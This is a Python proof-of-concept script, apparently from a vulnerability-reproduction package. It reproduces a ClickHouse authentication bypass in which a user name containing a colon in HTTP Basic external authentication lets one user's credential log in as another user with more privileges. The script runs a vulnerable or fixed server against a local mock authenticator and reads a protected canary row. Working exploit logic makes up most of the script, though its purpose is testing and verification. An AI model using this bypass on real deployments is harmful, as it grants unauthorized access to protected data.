#!/usr/bin/env python3
"""
vulnz-2464 — ClickHouse HTTP Basic external authentication: user-name colon
identity confusion (auth bypass leading to privilege escalation).

Upstream fix: commit b9a723720d960ad172060fb4d3582d6901f5a831
"Refuse a user name with a colon in HTTP Basic external authentication"
(cherry-picked to 26.9 / 26.8; first fixed releases v26.9.56.21-stable and
v26.8.65.19-lts).

The driver boots a real clickhouse-server (vulnerable or fixed release) against
a local mock of an external HTTP authentication server that behaves per
RFC 7617: it splits the decoded Basic credentials at the *first* colon.
`HTTPBasicAuthClient` sends base64(user_name + ":" + password) without escaping
the user-id, so for the ClickHouse user `prefix_user:segment` and any password
the server checks the pair (`prefix_user`, `segment:<password>`).
`IAccessStorage::authenticateImpl` keeps the user it resolved by name and the
auth server reply carries no identity, so a credential valid for `prefix_user`
opens a session as `prefix_user:segment` with that user's grants.

Everything runs on loopback inside one container; no external network is used.

Usage:
    python3 poc.py --clickhouse /opt/ch/vulnerable/clickhouse \
                   --build vulnerable --release-tag v26.9.55.4-stable

Prints exactly one line prefixed with RESULT_JSON: holding the observations.
Exit code is 0 when the driver ran (assertions live in verify.sh).
"""

import argparse
import base64
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

POC_ID = "vulnz-2464"

# The two ClickHouse users of the scenario.
PREFIX_USER = "prefix_user"
PREFIX_USER_PASSWORD = "segment:secret"          # password of PREFIX_USER, contains a colon
COLON_USER = "prefix_user:segment"               # a *different* user whose name contains a colon
COLON_USER_LOCAL_PASSWORD = "local_password"     # COLON_USER's own sha256_password (unknown to the attacker)

# A row COLON_USER can read and PREFIX_USER cannot.
DB = "protected"
TABLE = "secrets"
CANARY = "vulnz-canary-7f3a"

# Credential pairs the external auth server accepts. (PREFIX_USER, PREFIX_USER_PASSWORD)
# is exactly what the mock sees when the client sends COLON_USER + any password p:
# raw "prefix_user:segment:p" is split into user=prefix_user, password="segment:p".
ACCEPTED = {
    (PREFIX_USER, PREFIX_USER_PASSWORD),
    ("good_user", "good_password"),
}


class AuthState:
    def __init__(self):
        self.lock = threading.Lock()
        self.count = 0
        self.seen = []


STATE = AuthState()


class AuthHandler(BaseHTTPRequestHandler):
    """Mock external HTTP authenticator (RFC 7617 Basic, split at first colon)."""

    protocol_version = "HTTP/1.1"

    def log_message(self, *args):  # keep stdout clean
        pass

    def _reply(self, code, body=b"", extra=None):
        self.send_response(code)
        for key, value in (extra or {}).items():
            self.send_header(key, value)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if not self.path.startswith("/basic_auth"):
            self._reply(404)
            return

        with STATE.lock:
            STATE.count += 1

        header = self.headers.get("Authorization", "")
        if not header.startswith("Basic "):
            self._reply(401, b"", {"WWW-Authenticate": 'Basic realm="vulnz"'})
            return

        raw = base64.b64decode(header[len("Basic "):]).decode("utf-8", "replace")
        # RFC 7617: the user-id is everything before the first colon.
        user, _, password = raw.partition(":")
        with STATE.lock:
            STATE.seen.append({"raw": raw, "user": user, "password": password})

        if (user, password) in ACCEPTED:
            self._reply(200, b"")
        else:
            self._reply(401, b"", {"WWW-Authenticate": 'Basic realm="vulnz"'})


CONFIG_XML = """<clickhouse>
    <logger>
        <level>warning</level>
        <console>1</console>
        <log>{dir}/server.log</log>
        <errorlog>{dir}/server.err.log</errorlog>
    </logger>
    <listen_host>127.0.0.1</listen_host>
    <tcp_port>{tcp}</tcp_port>
    <http_port>{http}</http_port>
    <interserver_http_port>{interserver}</interserver_http_port>
    <path>{dir}/data/</path>
    <tmp_path>{dir}/data/tmp/</tmp_path>
    <user_files_path>{dir}/data/user_files/</user_files_path>
    <access_control_path>{dir}/data/access/</access_control_path>
    <users_config>{dir}/users.xml</users_config>
    <default_profile>default</default_profile>
    <default_database>default</default_database>
    <mark_cache_size>268435456</mark_cache_size>
    <http_authentication_servers>
        <basic_server>
            <uri>http://127.0.0.1:{auth}/basic_auth</uri>
            <connection_timeout_ms>2000</connection_timeout_ms>
            <receive_timeout_ms>2000</receive_timeout_ms>
            <send_timeout_ms>2000</send_timeout_ms>
            <max_tries>1</max_tries>
        </basic_server>
    </http_authentication_servers>
    <user_directories>
        <users_xml>
            <path>{dir}/users.xml</path>
        </users_xml>
        <local_directory>
            <path>{dir}/data/access/</path>
        </local_directory>
    </user_directories>
</clickhouse>
"""

USERS_XML = """<clickhouse>
    <profiles>
        <default/>
    </profiles>
    <quotas>
        <default/>
    </quotas>
    <users>
        <default>
            <password></password>
            <networks replace="replace"><ip>::/0</ip></networks>
            <profile>default</profile>
            <quota>default</quota>
            <access_management>1</access_management>
        </default>
    </users>
</clickhouse>
"""


def wait_for_port(port, timeout=120.0):
    deadline = time.time() + timeout
    while time.time() < deadline:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.settimeout(1.0)
            try:
                sock.connect(("127.0.0.1", port))
                return True
            except OSError:
                time.sleep(0.2)
    return False


def run_client(ch, tcp_port, sql, user=None, password=None):
    cmd = [ch, "client", "--host", "127.0.0.1", "--port", str(tcp_port), "-q", sql]
    if user is not None:
        cmd += ["--user", user]
    if password is not None:
        cmd += ["--password", password]
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=90)
    except subprocess.TimeoutExpired:
        return {"rc": 124, "out": "", "err": "timeout"}
    return {"rc": proc.returncode, "out": proc.stdout.strip(), "err": proc.stderr.strip()}


def http_query(http_port, sql, user, password):
    request = urllib.request.Request(
        f"http://127.0.0.1:{http_port}/",
        data=sql.encode(),
        headers={"X-ClickHouse-User": user, "X-ClickHouse-Key": password},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=90) as response:
            return {"status": response.status, "body": response.read().decode("utf-8", "replace").strip()}
    except urllib.error.HTTPError as exc:
        return {"status": exc.code, "body": exc.read().decode("utf-8", "replace").strip()}
    except Exception as exc:  # noqa: BLE001 - recorded as an observation
        return {"status": -1, "body": f"{type(exc).__name__}: {exc}"}


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--clickhouse", required=True)
    parser.add_argument("--build", required=True, choices=["vulnerable", "fixed"])
    parser.add_argument("--release-tag", required=True)
    parser.add_argument("--tcp-port", type=int, default=9000)
    parser.add_argument("--http-port", type=int, default=8123)
    parser.add_argument("--auth-port", type=int, default=8000)
    args = parser.parse_args()

    workdir = tempfile.mkdtemp(prefix="vulnz-2464-")
    os.makedirs(os.path.join(workdir, "data"), exist_ok=True)

    auth_server = ThreadingHTTPServer(("127.0.0.1", args.auth_port), AuthHandler)
    auth_server.daemon_threads = True
    threading.Thread(target=auth_server.serve_forever, daemon=True).start()

    config_path = os.path.join(workdir, "config.xml")
    with open(os.path.join(workdir, "users.xml"), "w", encoding="utf-8") as handle:
        handle.write(USERS_XML)
    with open(config_path, "w", encoding="utf-8") as handle:
        handle.write(
            CONFIG_XML.format(
                dir=workdir,
                tcp=args.tcp_port,
                http=args.http_port,
                auth=args.auth_port,
                interserver=args.tcp_port + 9,
            )
        )

    observations = {}
    server = None
    try:
        server = subprocess.Popen(
            [args.clickhouse, "server", "--config-file", config_path],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if not wait_for_port(args.tcp_port) or not wait_for_port(args.http_port):
            raise SystemExit(f"clickhouse-server did not start on ports {args.tcp_port}/{args.http_port}")

        def step(fn):
            before = STATE.count
            result = fn()
            delta = STATE.count - before
            if isinstance(result, dict):
                result["auth_requests_delta"] = delta
                return result
            return {"items": result, "auth_requests_delta": delta}

        observations["server_version"] = step(
            lambda: run_client(args.clickhouse, args.tcp_port, "SELECT version()")
        )

        setup = [
            f"CREATE DATABASE IF NOT EXISTS {DB}",
            f"CREATE TABLE IF NOT EXISTS {DB}.{TABLE} (id UInt8, v String) ENGINE = Memory",
            f"TRUNCATE TABLE {DB}.{TABLE}",
            f"INSERT INTO {DB}.{TABLE} VALUES (1, '{CANARY}')",
            f"CREATE USER IF NOT EXISTS {PREFIX_USER} IDENTIFIED WITH HTTP SERVER 'basic_server' SCHEME 'BASIC'",
            f"CREATE USER IF NOT EXISTS `{COLON_USER}` IDENTIFIED WITH HTTP SERVER 'basic_server' SCHEME 'BASIC', sha256_password BY '{COLON_USER_LOCAL_PASSWORD}'",
            f"GRANT SELECT ON {DB}.{TABLE} TO `{COLON_USER}`",
        ]
        observations["setup"] = step(
            lambda: [
                dict(sql=sql, **run_client(args.clickhouse, args.tcp_port, sql)) for sql in setup
            ]
        )

        observations["baseline_prefix_user_login"] = step(
            lambda: run_client(args.clickhouse, args.tcp_port, "SELECT currentUser()",
                               user=PREFIX_USER, password=PREFIX_USER_PASSWORD)
        )
        observations["baseline_prefix_user_canary_read"] = step(
            lambda: run_client(args.clickhouse, args.tcp_port, f"SELECT v FROM {DB}.{TABLE}",
                               user=PREFIX_USER, password=PREFIX_USER_PASSWORD)
        )
        observations["colon_login_foreign_password_native"] = step(
            lambda: run_client(args.clickhouse, args.tcp_port, "SELECT currentUser()",
                               user=COLON_USER, password="secret")
        )
        observations["colon_login_foreign_password_http"] = step(
            lambda: http_query(args.http_port, "SELECT currentUser()", COLON_USER, "secret")
        )
        observations["colon_login_foreign_password_canary_read"] = step(
            lambda: run_client(args.clickhouse, args.tcp_port, f"SELECT v FROM {DB}.{TABLE}",
                               user=COLON_USER, password="secret")
        )
        observations["colon_login_own_password"] = step(
            lambda: run_client(args.clickhouse, args.tcp_port, "SELECT currentUser()",
                               user=COLON_USER, password=COLON_USER_LOCAL_PASSWORD)
        )
        observations["colon_login_wrong_password"] = step(
            lambda: run_client(args.clickhouse, args.tcp_port, "SELECT currentUser()",
                               user=COLON_USER, password="definitely-wrong")
        )

        with STATE.lock:
            observations["auth_server_seen"] = list(STATE.seen)
            observations["auth_server_requests"] = STATE.count
    finally:
        if server is not None:
            server.terminate()
            try:
                server.wait(timeout=30)
            except subprocess.TimeoutExpired:
                server.kill()
        auth_server.shutdown()
        auth_server.server_close()
        shutil.rmtree(workdir, ignore_errors=True)

    record = {
        "poc_id": POC_ID,
        "build": args.build,
        "release_tag": args.release_tag,
        "expected_server_version": args.release_tag.lstrip("v").split("-")[0],
        "observations": observations,
    }
    print("RESULT_JSON:" + json.dumps(record, sort_keys=True))
    return 0


if __name__ == "__main__":
    sys.exit(main())
